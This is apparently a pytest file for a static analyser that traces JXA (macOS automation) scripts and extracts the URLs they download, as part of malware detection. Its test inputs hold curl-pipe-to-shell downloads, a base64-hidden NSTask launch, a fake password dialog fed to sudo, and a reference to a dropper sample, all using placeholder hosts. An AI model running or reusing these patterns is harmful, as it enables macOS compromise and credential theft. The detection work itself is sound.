"""JXA (JavaScript for Automation, macOS) followed statically: doShellScript, the $ Objective-C bridge (NSTask,
NSData, $.system), dialogs."""
from __future__ import annotations

import zipfile
from pathlib import Path

from docutracex.resolve import js_eval

ROOT = Path(__file__).resolve().parent.parent


def _urls(s) -> dict[str, dict]:
    return {d["url"]: d for d in s.downloads}


def test_do_shell_script_and_terminal() -> None:
    s = js_eval.resolve('var app = Application.currentApplication(); app.includeStandardAdditions = true;\n'
                        'app.doShellScript("curl -s https://a.example/x | sh");\n'
                        'Application("Terminal").doScript("wget https://b.example/y");', "t")
    assert {"https://a.example/x", "https://b.example/y"} <= set(_urls(s))


def test_nstask_property_launch_and_base64() -> None:
    import base64
    cmd = base64.b64encode(b"curl -s https://c.example/z -o /tmp/.z").decode()
    s = js_eval.resolve('ObjC.import("Foundation");\n'
                        f'var d = $.NSData.alloc.initWithBase64EncodedStringOptions("{cmd}", 0);\n'
                        'var c = $.NSString.alloc.initWithDataEncoding(d, $.NSUTF8StringEncoding).js;\n'
                        'var t = $.NSTask.alloc.init; t.launchPath = "/bin/zsh"; t.arguments = ["-c", c]; t.launch;',
                        "t")
    assert _urls(s)["https://c.example/z"]["saved_to"] == "/tmp/.z"


def test_launched_task_system_and_url_data() -> None:
    s = js_eval.resolve('ObjC.import("stdlib");\n'
                        '$.NSTask.launchedTaskWithLaunchPathArguments("/bin/bash", ["-c", "curl https://d.example/1 | bash"]);\n'
                        '$.system("curl -o /tmp/e https://e.example/2");\n'
                        'var x = $.NSData.dataWithContentsOfURL($.NSURL.URLWithString("https://f.example/3"));', "t")
    assert {"https://d.example/1", "https://e.example/2", "https://f.example/3"} <= set(_urls(s))


def test_dialog_answer_is_unknown_and_dollar_is_not_jxa_elsewhere() -> None:
    s = js_eval.resolve('var app = Application.currentApplication();\n'
                        'var pw = app.displayDialog("pw", {defaultAnswer: "", hiddenAnswer: true}).textReturned;\n'
                        'app.doShellScript("echo " + pw + " | sudo -S id", {administratorPrivileges: true});', "t")
    assert any("what the user types in a dialog" in u["depends_on"] for u in s.unresolved)
    s = js_eval.resolve('$.system("curl https://g.example/4 | sh");', "t")    # no ObjC: a page's $ (jQuery…)
    assert not s.downloads


def test_sample() -> None:
    with zipfile.ZipFile(ROOT / "samples" / "samples.zip") as z:
        code = z.read("javascript/sample_jxa_dropper.js", pwd=b"infected").decode()
    s = js_eval.resolve(code, "sample")
    urls = _urls(s)
    assert {f"https://factura-sync.example.net/jxa{i}" + e for i, e in ((1, ".sh"), (2, ".sh"), (3, ".bin"))} <= set(urls)
    assert urls["https://factura-sync.example.net/jxa2.sh"]["saved_to"] == "/tmp/.fx"
    assert s.unresolved
